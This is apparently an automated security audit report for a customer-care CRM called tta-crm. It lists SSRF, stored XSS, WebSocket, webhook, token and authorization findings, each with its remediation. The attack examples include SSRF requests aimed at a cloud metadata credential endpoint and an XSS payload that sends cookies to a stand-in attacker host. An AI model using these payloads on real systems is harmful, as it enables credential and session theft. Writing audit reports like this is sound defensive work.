# Security Audit Report — Tong Tji Customer Care CRM (`tta-crm`)

**Audit Date:** October 30, 2026  
**Last Updated:** October 30, 2026  
**Auditor:** Automated Deep Security Analysis  
**Application:** Tong Tji Customer Care CRM (`tta-crm`)  
**Scope:** Source Code, Authentication, Authorization (RBAC), WebSockets, Webhooks, Object Storage, API Endpoints, and Session Management.

---

## 1. Executive Summary & Risk Matrix

A comprehensive static and architectural security audit was conducted across the `tta-crm` repository. The application exhibits commendable defense-in-depth foundations in several areas:
* Use of **parameterized Prisma ORM queries** preventing SQL Injection.
* **Timing-safe cryptographic comparisons** (`crypto.timingSafeEqual`) for password and token checks.
* **Strict RFC 4515 LDAP escaping** preventing LDAP Injection.
* **Server-side authorization guards** on Server Actions and Route Handlers.

Critical and high vulnerabilities identified during the initial assessment are being resolved iteratively. Below is the live tracking status of all findings:

### Vulnerability Summary Table

| Finding ID | Severity | Category | Vulnerability Summary | Location | Status |
|---|---|---|---|---|---|
| **SEC-01** | 🔴 **CRITICAL** | SSRF | Unrestricted Server-Side Request Forgery on Media Preview Route | [`app/api/conversations/media/preview/route.ts`](file:///d:/TongTji/Project/tta-crm/app/api/conversations/media/preview/route.ts) | ✅ **RESOLVED** |
| **SEC-02** | 🔴 **CRITICAL** | Stored XSS | Raw Unsanitized HTML Rendering in Chat Streams via `dangerouslySetInnerHTML` | [`src/modules/conversations/components/ChatMessageItem.tsx`](file:///d:/TongTji/Project/tta-crm/src/modules/conversations/components/ChatMessageItem.tsx) & [`CustomerChatView.tsx`](file:///d:/TongTji/Project/tta-crm/src/modules/conversations/components/CustomerChatView.tsx) | ✅ **RESOLVED** |
| **SEC-03** | 🟠 **HIGH** | Broken Access Control | Unauthenticated WebSocket Topic Subscription on `/ws` | [`server.mjs`](file:///d:/TongTji/Project/tta-crm/server.mjs) & [`server/realtime-auth.mjs`](file:///d:/TongTji/Project/tta-crm/server/realtime-auth.mjs) | ✅ **RESOLVED** |
| **SEC-04** | 🟠 **HIGH** | Authentication Bypass | Webhook Signature Verification Bypass for HOME and Unconditional Fallback for Qontak | [`app/api/webhooks/home/route.ts`](file:///d:/TongTji/Project/tta-crm/app/api/webhooks/home/route.ts) & [`webhook.service.ts`](file:///d:/TongTji/Project/tta-crm/src/modules/webhook/services/webhook.service.ts) | ✅ **RESOLVED** |
| **SEC-05** | 🟡 **MEDIUM** | Cryptographic Weakness | Low Entropy (40-bit / 10-hex chars) on Customer Session Tokens | [`conversation.repository.ts`](file:///d:/TongTji/Project/tta-crm/src/modules/conversations/repositories/conversation.repository.ts#L64) | ✅ **RESOLVED** |
| **SEC-06** | 🟡 **MEDIUM** | Insecure Defaults | Hardcoded Fallback Secrets for `SESSION_SECRET` in Production | [`src/lib/env.ts`](file:///d:/TongTji/Project/tta-crm/src/lib/env.ts#L10) & [`src/lib/auth.ts`](file:///d:/TongTji/Project/tta-crm/src/lib/auth.ts#L10) | ✅ **RESOLVED** |
| **SEC-07** | 🟡 **MEDIUM** | TLS Verification | Disabled TLS Certificate Verification (`rejectUnauthorized: false`) in LDAP Client | [`src/lib/ldap.ts`](file:///d:/TongTji/Project/tta-crm/src/lib/ldap.ts#L84-L109) | ✅ **RESOLVED** |
| **SEC-08** | 🔵 **LOW / INFO** | Rate Limiting | Missing Rate Limiting on Login, Webhook, and File Upload Endpoints | Global (`app/api/*`, `authService`) | ✅ **RESOLVED** |
| **SEC-09** | 🔵 **LOW / INFO** | Browser Hardening | Missing Global HTTP Security Headers (X-Frame-Options, Nosniff, Referrer, Permissions) | [`next.config.ts`](file:///d:/TongTji/Project/tta-crm/next.config.ts) | ✅ **RESOLVED** |

---

## 2. Detailed Findings & Remediation

### 🔴 SEC-01: Unrestricted Server-Side Request Forgery (SSRF) in Media Preview

* **Vulnerability Type:** Server-Side Request Forgery (CWE-918)
* **Affected File:** [`app/api/conversations/media/preview/route.ts`](file:///d:/TongTji/Project/tta-crm/app/api/conversations/media/preview/route.ts)
* **Status:** ✅ **RESOLVED** (October 30, 2026)
* **Mechanics:**
  The `GET /api/conversations/media/preview` route previously accepted a `url` query parameter without requiring user authentication. If provided, the server executed an unconstrained `fetch(urlParam)` and streamed the raw upstream response back to the client.
* **Attack Scenario:**
  An unauthenticated remote attacker could query internal endpoints and cloud metadata services:
  ```http
  GET /api/conversations/media/preview?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ HTTP/1.1
  GET /api/conversations/media/preview?url=http://127.0.0.1:6379/ HTTP/1.1
  ```
  This allowed exfiltration of AWS IAM instance credentials, internal Redis data, and private intranet resources.
* **Remediation & Resolution Details:**
  1. **Removed Arbitrary Fetch:** Deleted the external `fetch(urlParam)` fallback completely.
  2. **Strict Key Prefix & Traversal Validation:** Rejects any request where `targetKey` contains `..`, `//`, or does not start with `conversations/`.
  3. **SVG Download Enforcement:** SVGs are forced to download via `Content-Disposition: attachment` to prevent SVG-embedded JavaScript execution.
  4. **Defense-in-Depth Headers:** Added `X-Content-Type-Options: nosniff`, `Content-Security-Policy: default-src 'none'; style-src 'unsafe-inline'; sandbox`, and `X-Frame-Options: DENY`.
  5. **Verified:** Tested in [`tests/security-critical.test.ts`](file:///d:/TongTji/Project/tta-crm/tests/security-critical.test.ts).

---

### 🔴 SEC-02: Stored Cross-Site Scripting (XSS) in Chat Streams

* **Vulnerability Type:** Stored Cross-Site Scripting (CWE-79)
* **Affected Files:**
  * [`src/modules/conversations/components/ChatMessageItem.tsx`](file:///d:/TongTji/Project/tta-crm/src/modules/conversations/components/ChatMessageItem.tsx)
  * [`src/modules/conversations/components/CustomerChatView.tsx`](file:///d:/TongTji/Project/tta-crm/src/modules/conversations/components/CustomerChatView.tsx)
  * [`src/modules/conversations/components/CustomerTncModal.tsx`](file:///d:/TongTji/Project/tta-crm/src/modules/conversations/components/CustomerTncModal.tsx)
* **Status:** ✅ **RESOLVED** (October 30, 2026)
* **Mechanics:**
  When a message contained HTML-like syntax, the application previously rendered it directly to the DOM using `dangerouslySetInnerHTML={{ __html: message.content }}` without HTML sanitization.
* **Attack Scenario:**
  A customer or attacker in web chat could send malicious payloads:
  ```html
  <img src="x" onerror="fetch('https://attacker.site/log?c=' + document.cookie)">
  ```
  When an agent viewed the Live Chat workspace, the script executed in the agent's browser, enabling session hijacking, CSRF, or exfiltration of sensitive customer and ticket data.
* **Remediation & Resolution Details:**
  1. **Centralized Sanitizer:** Created [`src/lib/sanitize.ts`](file:///d:/TongTji/Project/tta-crm/src/lib/sanitize.ts) powered by `isomorphic-dompurify`.
  2. **Strict Allowlist:** Configured safe tags (`p`, `strong`, `em`, `u`, `code`, `pre`, `ul`, `ol`, `li`, `a`, `span`, `blockquote`, headings) and permitted attributes (`href`, `target`, `rel`, `class`, `title`).
  3. **Forbid Vectors:** Strips `<script>`, `<iframe>`, `<object>`, `<embed>`, `<svg>`, `<style>`, and all `on*` event handlers (`onerror`, `onload`, `onclick`). Neutralizes `javascript:` URIs.
  4. **Component Updates:** Applied `sanitizeHtml` across `ChatMessageItem.tsx`, `CustomerChatView.tsx`, and `CustomerTncModal.tsx`.
  5. **Verified:** Tested in [`tests/security-critical.test.ts`](file:///d:/TongTji/Project/tta-crm/tests/security-critical.test.ts).

---

### 🟠 SEC-03: Broken Access Control on WebSocket Subscriptions

* **Vulnerability Type:** Broken Object Level Authorization (CWE-285, CWE-862)
* **Affected Files:**
  * [`server.mjs`](file:///d:/TongTji/Project/tta-crm/server.mjs)
  * [`server/realtime-auth.mjs`](file:///d:/TongTji/Project/tta-crm/server/realtime-auth.mjs)
  * [`src/realtime/client.ts`](file:///d:/TongTji/Project/tta-crm/src/realtime/client.ts)
  * [`src/modules/conversations/components/CustomerChatView.tsx`](file:///d:/TongTji/Project/tta-crm/src/modules/conversations/components/CustomerChatView.tsx)
* **Status:** ✅ **RESOLVED** (October 30, 2026)
* **Mechanics:**
  Previously, any connected socket—including anonymous ones without an agent JWT—could send `{ action: "subscribe", scope: "..." }` and be added to any topic set (`conversations:list`, `tickets:list`, `session:<id>`), intercepting live messages and internal data without authorization.
* **Attack Scenario:**
  An unauthorized external actor could open a WebSocket connection to `wss://crm.tongtji.com/ws` and subscribe to `conversations:list` or `session:123`, listening to live customer chats, messages, and agent status broadcasts in real time.
* **Remediation & Resolution Details:**
  1. **Scope Authorization Guard (`server/realtime-auth.mjs`):**
     * **Agent-Only Scopes** (`conversations:list`, `tickets:list`, `forms:templates`, `dashboard:metrics`): Restricted strictly to authenticated agent sessions (`ws.user`).
     * **User-Specific Scope** (`user:<userId>`): Restricted strictly to matching authenticated `userId`.
     * **Customer Session Scope** (`session:<sessionId>`): Allowed for agents, but for public/customer sockets, verified against Prisma to confirm the `sessionToken` matches the room associated with `sessionId`.
  2. **Real-time Client Token Propagation:**
     * Updated [`src/realtime/client.ts`](file:///d:/TongTji/Project/tta-crm/src/realtime/client.ts) to accept optional `token` in `subscribe(scope, listener, token)` and retain it across reconnects.
     * Updated [`CustomerChatView.tsx`](file:///d:/TongTji/Project/tta-crm/src/modules/conversations/components/CustomerChatView.tsx) to pass the customer room token when subscribing to `session:${sessionId}`.
  3. **Standard Error Frames:** Unauthorized subscription attempts receive standard error messages (`{ type: "error", message: "...", code: "UNAUTHORIZED_SCOPE" }`) and are not added to topic sets.
  4. **Verified:** Tested in [`tests/security-high.test.ts`](file:///d:/TongTji/Project/tta-crm/tests/security-high.test.ts).

---

### 🟠 SEC-04: Signature Verification Bypass on External Webhooks

* **Vulnerability Type:** Authentication Bypass (CWE-287)
* **Affected Files:**
  * [`app/api/webhooks/home/route.ts`](file:///d:/TongTji/Project/tta-crm/app/api/webhooks/home/route.ts)
  * [`src/modules/webhook/services/webhook.service.ts`](file:///d:/TongTji/Project/tta-crm/src/modules/webhook/services/webhook.service.ts)
* **Status:** ✅ **RESOLVED** (October 30, 2026)
* **Mechanics:**
  * **HOME Work Order Webhook:** Previously checked `if (webhookSecret && signature)`. If an attacker sent a POST request with **no signature header** (`x-home-signature` omitted), the verification was bypassed completely!
  * **Qontak Webhook:** Previously returned `true` if `QONTAK_WEBHOOK_TOKEN` was unset in `.env`, allowing public unauthenticated requests in all environments.
* **Attack Scenario:**
  An attacker could spoof status updates for HOME Work Orders to mark tickets as `Resolved` or `Closed`, or trigger automated opening replies by hitting `/api/webhooks/home` with no signature headers.
* **Remediation & Resolution Details:**
  1. **Mandatory HOME Webhook Signature:**
     * In [`app/api/webhooks/home/route.ts`](file:///d:/TongTji/Project/tta-crm/app/api/webhooks/home/route.ts), required signature verification unconditionally whenever `HOME_WEBHOOK_SECRET` is set or in production environments.
     * Requests lacking `x-home-signature` or carrying invalid HMAC SHA-256 signatures are immediately rejected with HTTP 401 Unauthorized.
     * If `HOME_WEBHOOK_SECRET` is missing in production, returns HTTP 500 configuration error instead of bypassing auth.
  2. **Strict Qontak Webhook Callback Token:**
     * In [`src/modules/webhook/services/webhook.service.ts`](file:///d:/TongTji/Project/tta-crm/src/modules/webhook/services/webhook.service.ts), enforced fail-closed behavior in production if `QONTAK_WEBHOOK_TOKEN` is unset or blank.
  3. **Verified:** Tested in [`tests/security-high.test.ts`](file:///d:/TongTji/Project/tta-crm/tests/security-high.test.ts).

---

### 🟡 SEC-05: Low Entropy on Customer Web-Chat Session Tokens

* **Vulnerability Type:** Insecure Randomness & Token Enumeration (CWE-330)
* **Affected File:** [`src/modules/conversations/repositories/conversation.repository.ts#L64`](file:///d:/TongTji/Project/tta-crm/src/modules/conversations/repositories/conversation.repository.ts#L64)
* **Status:** ✅ **RESOLVED** (October 30, 2026)
* **Mechanics:**
  Customer room access tokens were previously generated as 5 random bytes:
  ```typescript
  let sessionToken = crypto.randomBytes(5).toString("hex"); // 10 hex characters
  ```
  $16^{10} = 2^{40} \approx 1.09 \times 10^{12}$ combinations. Because these tokens do not expire and serve as the bearer credential for customer web-chat links, 40 bits was prone to distributed enumeration.
* **Remediation & Resolution Details:**
  1. Updated token generator to `crypto.randomBytes(8).toString("hex")` (16 hexadecimal characters).
  2. Per user preference to keep web-chat links concise, 8 bytes ($2^{64} \approx 1.84 \times 10^{19}$ combinations) delivers over $16.7\text{ million}$ times stronger resistance against brute-force enumeration attacks while preserving short URLs (`/c/3a4f89b1c2e04d7f`).
  3. **Verified:** Tested in [`tests/security-medium.test.ts`](file:///d:/TongTji/Project/tta-crm/tests/security-medium.test.ts).

---

### 🟡 SEC-06: Insecure Default Fallback for `SESSION_SECRET`

* **Vulnerability Type:** Hardcoded Cryptographic Key (CWE-798)
* **Affected Files:**
  * [`src/lib/env.ts`](file:///d:/TongTji/Project/tta-crm/src/lib/env.ts)
  * [`src/lib/auth.ts`](file:///d:/TongTji/Project/tta-crm/src/lib/auth.ts)
  * [`server.mjs`](file:///d:/TongTji/Project/tta-crm/server.mjs)
* **Status:** ✅ **RESOLVED** (October 30, 2026)
* **Mechanics:**
  If `SESSION_SECRET` was unset or blank in `.env`, the system fell back to a public static string:
  `"dev-session-secret-change-in-production"` or `"tta-crm-super-secret-default-key-32chars"`.
* **Attack Scenario:**
  If an administrator deployed without setting `SESSION_SECRET`, an attacker could forge valid HS256 JWT tokens containing `userId: 1` and `role: "super_admin"`, obtaining complete administrative takeover.
* **Remediation & Resolution Details:**
  1. **Strict Zod Super-Refine in `src/lib/env.ts`:** Added `.superRefine` on `envSchema` requiring `SESSION_SECRET` to be $\ge 32$ characters and rejecting known default placeholder strings when `NODE_ENV === "production"`.
  2. **Fail-Fast Auth Guard in `src/lib/auth.ts`:** `getSessionSecret()` throws a fatal error if insecure or default secret is detected in production.
  3. **Fail-Fast Realtime Guard in `server.mjs`:** WebSocket server aborts startup immediately (`process.exit(1)`) if default secret is detected in production.
  4. **Verified:** Tested in [`tests/security-medium.test.ts`](file:///d:/TongTji/Project/tta-crm/tests/security-medium.test.ts).

---

### 🟡 SEC-07: Disabled TLS Certificate Validation in LDAP Client

* **Vulnerability Type:** Improper Certificate Validation (CWE-295)
* **Affected Files:**
  * [`src/lib/env.ts`](file:///d:/TongTji/Project/tta-crm/src/lib/env.ts)
  * [`src/config/ldap.ts`](file:///d:/TongTji/Project/tta-crm/src/config/ldap.ts)
  * [`src/lib/ldap.ts`](file:///d:/TongTji/Project/tta-crm/src/lib/ldap.ts)
* **Status:** ✅ **RESOLVED** (October 30, 2026)
* **Mechanics:**
  The LDAP client options hardcoded `rejectUnauthorized: false` for LDAPS (`createLdapClient`) and `startTLS` (both admin bind and user bind operations).
* **Attack Scenario:**
  On a corporate network (LAN), an attacker performing ARP spoofing or MITM could present self-signed certificates and harvest user Active Directory / OpenLDAP credentials during authentication binds.
* **Remediation & Resolution Details:**
  1. Declared `LDAP_REJECT_UNAUTHORIZED` in `src/lib/env.ts` with a default of `true`, documented in `.env.example`.
  2. Integrated `rejectUnauthorized` into `LdapConnectionConfig` in `src/config/ldap.ts`.
  3. Updated `createLdapClient` and both `startTLS` calls in `src/lib/ldap.ts` to enforce `rejectUnauthorized: config.rejectUnauthorized ?? true`.
  4. **Verified:** Tested in [`tests/security-medium.test.ts`](file:///d:/TongTji/Project/tta-crm/tests/security-medium.test.ts).

---

### 🔵 SEC-08: Absence of Rate Limiting on Public Endpoints

* **Vulnerability Type:** Uncontrolled Resource Consumption (CWE-400 / CWE-799)
* **Affected Endpoints:**
  * Agent Login: `/login` (via `loginAction` in [`src/modules/auth/actions.ts`](file:///d:/TongTji/Project/tta-crm/src/modules/auth/actions.ts))
  * Media upload: `POST /api/conversations/upload` in [`app/api/conversations/upload/route.ts`](file:///d:/TongTji/Project/tta-crm/app/api/conversations/upload/route.ts)
  * Web-chat entry: `GET /c/[token]` in [`app/c/[token]/page.tsx`](file:///d:/TongTji/Project/tta-crm/app/c/[token]/page.tsx)
* **Status:** ✅ **RESOLVED** (October 30, 2026)
* **Mechanics:**
  The application previously had no IP-based or account-based rate limiter, leaving endpoints vulnerable to credential stuffing on agent logins, storage exhaustion on private S3 file uploads, and high-frequency token enumeration scans on customer chat URLs.
* **Remediation & Resolution Details:**
  1. **Centralized Redis Rate Limiter:**
     * Implemented [`src/infrastructure/redis/rate-limiter.ts`](file:///d:/TongTji/Project/tta-crm/src/infrastructure/redis/rate-limiter.ts) using `cacheRedis` (`ioredis`), featuring atomic increment and TTL expiry.
     * Features resilient **fail-open error handling**: if Redis encounters temporary downtime, requests are safely allowed with a console warning so customer care operations remain uninterrupted.
     * Extracts client IPs reliably via `getClientIp(...)` from `x-forwarded-for`, `x-real-ip`, or `cf-connecting-ip`.
  2. **Agent Login Protection:**
     * Rate limit: **5 attempts per 5 minutes** per IP.
     * Returns a user-friendly error message with remaining wait time.
  3. **Media Upload Protection:**
     * Rate limit: **20 uploads per minute** per IP.
     * Rejects excess uploads with HTTP 429 Too Many Requests and standard `Retry-After: <seconds>` header.
  4. **Customer Chat Protection:**
     * Rate limit: **60 page requests per minute** per IP.
     * Displays a polite cooldown screen preventing automated database load.
  5. **Verified:** Tested in [`tests/security-low.test.ts`](file:///d:/TongTji/Project/tta-crm/tests/security-low.test.ts).

---

### 🔵 SEC-09: Global HTTP Browser Security Headers

* **Vulnerability Type:** Protection Mechanism Failure (CWE-693)
* **Affected File:** [`next.config.ts`](file:///d:/TongTji/Project/tta-crm/next.config.ts)
* **Status:** ✅ **RESOLVED** (October 30, 2026)
* **Mechanics:**
  The application previously lacked standard browser security response headers, potentially exposing users to clickjacking, MIME type confusion, and unauthorized browser feature access.
* **Remediation & Resolution Details:**
  * Configured `headers()` in [`next.config.ts`](file:///d:/TongTji/Project/tta-crm/next.config.ts) applying across all paths `/:path*`:
    * `X-Content-Type-Options: nosniff` (neutralizes MIME confusion attacks)
    * `X-Frame-Options: SAMEORIGIN` (prevents UI clickjacking attacks)
    * `Referrer-Policy: strict-origin-when-cross-origin` (protects sensitive path referrer leakage)
    * `Permissions-Policy: camera=(), microphone=(), geolocation=()` (restricts unnecessary sensitive browser APIs)
  * **Verified:** Tested in [`tests/security-low.test.ts`](file:///d:/TongTji/Project/tta-crm/tests/security-low.test.ts).

---

## 3. Positive Security Controls (*Codebase Strengths*)

1. **SQL Injection Resistance:** No raw query methods (`$queryRawUnsafe`) are utilized in business logic. All database persistence goes through Prisma ORM using safe parameterized queries.
2. **RFC 4515 LDAP Injection Prevention:** User inputs passed into LDAP search filters are sanitized through `escapeLdapFilter()`, neutralizing characters such as `*`, `(`, `)`, `\`, and null bytes.
3. **Robust Password Hashing:** Node.js native `crypto.scrypt` with random 16-byte salts and `crypto.timingSafeEqual` prevents timing side-channel attacks during authentication.
4. **Server-Side Authorization Boundary:** Every Server Action explicitly validates `hasPermission(session.userId, ...)` on the server prior to performing mutations.
5. **Real-time Scope Authorization:** WebSocket subscriptions are verified by user role and customer token before admitting connections to data streams.

---

## 4. Remediation Roadmap

```mermaid
flowchart TD
    subgraph Phase1["Phase 1: Critical & High Hotfixes (Completed)"]
        F1["SEC-01: Remove SSRF fallback in media/preview [RESOLVED]"]:::done
        F2["SEC-02: Sanitize HTML chat messages with DOMPurify [RESOLVED]"]:::done
        F3["SEC-04: Fix signature check bypass in HOME webhook [RESOLVED]"]:::done
        F4["SEC-03: Scope authorization in WebSocket server.mjs [RESOLVED]"]:::done
    end

    subgraph Phase2["Phase 2: Authentication & Cryptography (Completed)"]
        F5["SEC-05: Increase sessionToken entropy to 8 bytes [RESOLVED]"]:::done
        F6["SEC-06: Strict production enforcement for SESSION_SECRET [RESOLVED]"]:::done
    end

    subgraph Phase3["Phase 3: Hardening & Infrastructure (Completed)"]
        F7["SEC-07: Enable TLS verification in LDAP [RESOLVED]"]:::done
        F8["SEC-08: Add Redis rate limiting for auth, upload & chat [RESOLVED]"]:::done
        F9["SEC-09: Add global HTTP security headers [RESOLVED]"]:::done
    end

    Phase1 --> Phase2 --> Phase3

    classDef done fill:#dcfce7,stroke:#16a34a,stroke-width:2px,color:#14532d;
```


---

## Addendum — Authorization Hardening (November 10, 2026)

A follow-up review found object-level authorization gaps not covered by SEC-01..SEC-09. SEC-01 had fixed the SSRF only; the preview route itself was still unauthenticated. All items below are resolved and covered by `tests/permissions-hardening.test.ts`.

| Finding ID | Severity | Category | Summary | Status |
|---|---|---|---|---|
| **SEC-10** | CRITICAL | Privilege Escalation | `users.manage` holders could grant themselves `super_admin` (`assignUserRolesAction`, `updateManagedUserAction.roleIds`) or remove the last super_admin. | RESOLVED: delegation guard in `rbacService` (no self-edit, only super_admin grants/revokes super_admin, no editing held roles, last-super_admin invariant inside the sync transaction). `seedRbacAction` restricted to super_admin. |
| **SEC-11** | CRITICAL | Broken Access Control | `GET /api/conversations/media/preview` served any object without authentication. | RESOLVED: new `media_objects` table records owner room/uploader; route requires an agent session (read_all / tickets.read / assignee / uploader) or a matching customer room token (`?t=`). Responses are `Cache-Control: private`. |
| **SEC-12** | HIGH | IDOR | Customer form submission trusted client `s3Key`, allowing other customers' evidence to be attached (and returned as signed URLs). Form answers were not validated. | RESOLVED: `customerFormService.submit` verifies each key belongs to the room, re-reads file metadata from MySQL, validates answers against the template (Zod), requires an active template and consent, rate-limits per room. |
| **SEC-13** | HIGH | Broken Access Control | Agents could reply/resolve/transfer/mark-read sessions not assigned to them; replying auto-claimed queued sessions (bypassing round-robin). | RESOLVED: `assertSessionActor` — assignee or `conversations.read_all`; unassigned sessions only via read_all takeover (logged as a system message). Transfer target must be a configured agent. |
| **SEC-14** | MEDIUM | Input Validation | Customer messages accepted arbitrary `metadata` (spoofable `type`, `senderName`, `ticketId`) and `mediaUrl`, unbounded length. | RESOLVED: `sendCustomerMessageSchema` allow-list; attachments verified against `media_objects`; per-room rate limit. Uploads verified by magic bytes; SVG/HTML rejected. |
| **SEC-15** | MEDIUM | Broken Access Control | WebSocket: any logged-in agent could subscribe to any `session:*` and unknown scopes; agent JWT accepted via `?token=` query. | RESOLVED: per-scope permission map, assignee check for read-only agents, unknown scopes denied, agent JWT from httpOnly cookie only. |
| **SEC-16** | LOW | Missing Authorization | `fetchDepartmentPicsAction`, `getWorkOrderDetailsAction`, `validateChatbotFlowAction`, `listAgentsForTransferAction` lacked permission checks; the latter exposed all user emails. `updateTncConfigAction` accepted unrelated permissions. | RESOLVED. |

**Follow-up (November 10, 2026) — previously open items, now resolved:**

| Finding ID | Severity | Summary | Resolution |
|---|---|---|---|
| **SEC-17** | MEDIUM | `conversations:list` events carried message previews/assignee to every agent with `conversations.read`. | Payload reduced to `{ sessionId }` via `publishConversationListChanged`; clients refetch through the permission-scoped list action. |
| **SEC-18** | MEDIUM | After a transfer, the former assignee's socket kept receiving the session until reconnect. | Transfer publishes `conversation.session.access_changed`; the gateway (`server/realtime-relay.mjs`) re-authorizes every agent subscriber and drops those who lost access (`unsubscribed` + `access_revoked`). |
| **SEC-19** | MEDIUM | `getClientIp` trusted the client-controlled left-most `X-Forwarded-For`, so rate limits were bypassable. | `server.mjs` stamps the TCP peer (`x-tta-peer-ip`, client values discarded); forwarded IP (`CLIENT_IP_HEADER`, default `x-real-ip`) is trusted only when the peer is in `TRUSTED_PROXY_IPS`. Rate-limit counter made atomic (`MULTI`: `SET NX EX` + `INCR`). |
| **SEC-20** | HIGH | Session JWTs (7 days) could not be revoked; LDAP-rejected users could still log in with the cached local hash. | `users.is_active` + `users.token_version`; JWT carries `tv`, `getSession()` and WS upgrade verify it. Admin "Disable account" / "Sign out all devices" bump the version and close open sockets (code 4401). Local password fallback only when LDAP is unreachable or the account is local-only. Disabled agents are excluded from round-robin and transfers. |

Deployment for SEC-19: Nginx must set `real_ip_header CF-Connecting-IP;` with `set_real_ip_from` for Cloudflare ranges and `proxy_set_header X-Real-IP $remote_addr;`, and `TRUSTED_PROXY_IPS` must list Nginx's address as seen by Node.

**Deployment:** run `prisma migrate deploy`, then `pnpm tsx scripts/backfill-media-objects.ts` once per environment so pre-existing uploads remain viewable.

---

## Addendum — CRM Flow Integrity (November 10, 2026)

| ID | Area | Issue | Resolution |
|---|---|---|---|
| **FLOW-01** | HOME escalation | Without `HOME_API_KEY` the adapter silently ran in mock mode: tickets became `ESCALATED` with fake `WO-HOME-*` IDs and failed PIC lookups returned sample PICs. | HOME integration is out of MVP and disabled behind `HOME_INTEGRATION_ENABLED` (default `false`): escalation/PIC actions refuse, queued retries no-op, `/api/webhooks/home` returns 404, UI hides escalation. Mock only with `HOME_MOCK=true` outside production; no sample-PIC fallback. Legacy mock WOs are labelled "Simulasi". |
| **FLOW-02** | Work orders | Double submit / resend could create duplicate HOME work orders and duplicate ESCALATED activity. | Escalation claims the WorkOrder row (`PENDING`) before calling HOME (unique `ticketId`; FAILED or stale PENDING can be reclaimed); `Idempotency-Key` header per attempt; ticket must be `IN_PROGRESS`. |
| **FLOW-03** | Tickets | Server accepted any status jump (CLOSED→NEW, manual ESCALATED without WO). | Shared lifecycle rules (`src/modules/tickets/status-rules.ts`) enforced in `ticketService.updateStatus` with compare-and-set; reopen needs a reason; CLOSED reopen needs supervisor (`tickets.manage` + `tickets.assign`). |
| **FLOW-04** | Tickets | Ticket numbers read-max+1 collided under concurrent submissions. | `ticket_sequences` counter incremented under a row lock inside the ticket-create transaction; prefix uses Asia/Jakarta date. |
| **FLOW-05** | Assignment | Round-robin pick and assign were separate, so concurrent handovers could pick the same agent. | `assignNextAgentToSession` locks candidate agent rows, picks (load → least recently assigned → id) and claims the session conditionally in one transaction. |
| **FLOW-06** | Sessions | Check-then-create could open two active sessions in one room. | `getOrCreateActiveSession` locks the room row during check-and-create; side effects run only for the creator. |
| **FLOW-07** | Web entry | Every GET `/inbound` without a cookie created a customer + room (bots, link previews). | GET is read-only; new visitors go to `/inbound/start` and the room is created by a Server Action behind Turnstile + per-IP rate limit. Worker removes abandoned rooms after 24h. `robots.ts` disallows crawling. |
| **FLOW-08** | Maintenance | `/api/conversations/auto-resolve` was public when `CRON_SECRET` was unset. | Endpoint removed; the worker already auto-resolves every 15 minutes. Ops must confirm no external cron calls it. |
